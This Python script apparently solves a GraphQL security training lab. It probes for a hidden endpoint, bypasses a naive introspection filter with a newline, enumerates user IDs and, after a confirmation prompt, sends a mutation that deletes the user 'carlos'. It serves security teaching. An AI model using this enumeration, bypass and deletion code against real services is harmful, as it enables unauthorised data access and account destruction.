"""
The lab hides its GraphQL endpoint and applies a simple check against introspection.
This script walks through the discovery and enumeration steps, shows discovered
schema operations, and asks for confirmation before sending the destructive mutation:
  1) probe common paths via GET to locate the hidden GraphQL endpoint,
  2) test an introspection bypass and print discovered queries/mutations/types,
  3) check small user IDs against getUser to find the ID belonging to TARGET_USERNAME,
  4) ask for confirmation before running deleteOrganizationUser to remove TARGET_USERNAME.

Fill in the lab URL before running the script.
"""

import requests

#======================== VARIABLES ========================

URL = ""  # FILL WITH THE GENERATED URL OF THE LAB
cookie = ""  # if needed fill the session cookie

TARGET_USERNAME = "carlos"  # username to look up
MAX_USER_ID = 10  # upper bound for checking user IDs

CANDIDATE_PATHS = [
    "/graphql",
    "/graphql/v1",
    "/graphql/console",
    "/graphql/api",
    "/api",
    "/api/graphql",
    "/v1/graphql",
    "/query",
]

#========================================================

cookies = {"session": cookie} if cookie else {}


def gql_get(endpoint, query):
    """Send a GraphQL query as a GET request (this lab's endpoint only responds to GET)."""
    resp = requests.get(endpoint, params={"query": query}, cookies=cookies, timeout=10)
    return resp


def find_endpoint():
    """Probe candidate paths with a basic query to locate the GraphQL endpoint."""
    print("[*] Step 1: Probing candidate paths...")
    for path in CANDIDATE_PATHS:
        test_url = URL.rstrip("/") + path
        try:
            resp = gql_get(test_url, "query{__typename}")
        except requests.RequestException as e:
            print(f"    {path:<20} error: {e}")
            continue

        if resp.status_code == 200 and '"__typename"' in resp.text:
            print(f"[+] Found GraphQL endpoint: {test_url}")
            return test_url
        print(f"    {path:<20} status {resp.status_code}")

    return None


# The real newline right after "__schema" is intentional (not just formatting).
# A naive check looking for the literal substring "__schema{" can be bypassed with
# whitespace/line breaks while keeping the GraphQL query valid.
INTROSPECTION_PROBE = """
query IntrospectionProbe {
  __schema
 {
    queryType { name }
    mutationType { name }
    types {
      kind
      name
      fields(includeDeprecated: true) {
        name
      }
    }
  }
}
"""


def print_schema_summary(schema):
    """Print available queries, mutations, and non-internal object types."""
    query_type = (schema.get("queryType") or {}).get("name")
    mutation_type = (schema.get("mutationType") or {}).get("name")
    types = schema.get("types") or []

    for t in types:
        if t.get("kind") != "OBJECT":
            continue
        t_name = t.get("name", "")
        if t_name.startswith("__"):
            continue

        fields = [f.get("name") for f in (t.get("fields") or []) if f.get("name")]
        label = t_name
        if t_name == query_type:
            label += " [Query]"
        elif t_name == mutation_type:
            label += " [Mutation]"
        print(f"    - {label}: {', '.join(fields) if fields else '(no fields)'}")


def check_introspection(endpoint):
    """Verify whether the simple introspection check can be bypassed and list schema info."""
    print("\n[*] Step 2: Checking introspection bypass...")
    resp = gql_get(endpoint, INTROSPECTION_PROBE)
    try:
        data = resp.json()
    except ValueError:
        print(f"[-] Non-JSON response (HTTP {resp.status_code}): {resp.text[:200]}")
        return False

    if "errors" in data and not data.get("data"):
        print("[-] Introspection still blocked:", data["errors"])
        return False

    print("[+] Introspection bypass works. Discovered schema items:")
    schema = (data.get("data") or {}).get("__schema")
    if schema:
        print_schema_summary(schema)
    else:
        print("    (no __schema field returned in response)")
    return True


def find_target_user_id(endpoint, username):
    """Check integer IDs in batches and warn if no users appear in a batch."""
    print(f"\n[*] Step 3: Looking up user ID for '{username}'...")
    start_id = 0

    while True:
        end_id = start_id + MAX_USER_ID
        found_any_user = False
        print(f"    Checking IDs {start_id}..{end_id - 1}...")

        for uid in range(start_id, end_id):
            query = f"{{ getUser(id: {uid}) {{ id username }} }}"
            try:
                resp = gql_get(endpoint, query)
                user = resp.json()["data"]["getUser"]
            except (requests.RequestException, KeyError, ValueError, TypeError):
                continue

            if user:
                found_any_user = True
                if user.get("username") == username:
                    print(f"[+] Found '{username}' with id = {uid}")
                    return uid

        if not found_any_user:
            print(f"    [!] No existing users found in IDs {start_id}..{end_id - 1}; no further IDs visible in this range.")
        else:
            print(f"    '{username}' not found in {start_id}..{end_id - 1}.")

        try:
            choice = input(
                f"    Scan the next {MAX_USER_ID} IDs ({end_id}..{end_id + MAX_USER_ID - 1})? [y/N]: "
            ).strip().lower()
        except EOFError:
            print("[-] No interactive input available; stopping search.")
            return None

        if choice not in ("y", "yes"):
            print("[*] Search stopped by user.")
            return None

        start_id = end_id


def delete_user(endpoint, user_id, username):
    """Ask for confirmation before running deleteOrganizationUser for the target user."""
    mutation = f"mutation {{ deleteOrganizationUser(input: {{id: {user_id}}}) {{ user {{ id }} }} }}"
    print("\n[*] Step 4: Confirmation required before modifying data")
    print(f"    Target mutation: {mutation}")

    try:
        choice = input(f"    Delete user '{username}' (id={user_id})? [y/N]: ").strip().lower()
    except EOFError:
        print("[-] No interactive input available; skipping deletion.")
        return False

    if choice not in ("y", "yes"):
        print("[*] Deletion skipped. No changes were sent to the server.")
        return False

    print(f"[*] Deleting user '{username}' (id={user_id})...")
    resp = gql_get(endpoint, mutation)
    print("[+] Server response:", resp.text)
    return True


if __name__ == "__main__":
    if not URL:
        raise SystemExit("Fill in the URL variable first.")

    endpoint = find_endpoint()
    if not endpoint:
        raise SystemExit("Endpoint not found. Add more paths to CANDIDATE_PATHS and try again.")

    check_introspection(endpoint)

    target_id = find_target_user_id(endpoint, TARGET_USERNAME)
    if target_id is None:
        raise SystemExit(f"'{TARGET_USERNAME}' was not found; exiting.")

    deleted = delete_user(endpoint, target_id, TARGET_USERNAME)
    if deleted:
        print("\nUser is deleted.")
    else:
        print("\nFinished without deleting the user.")
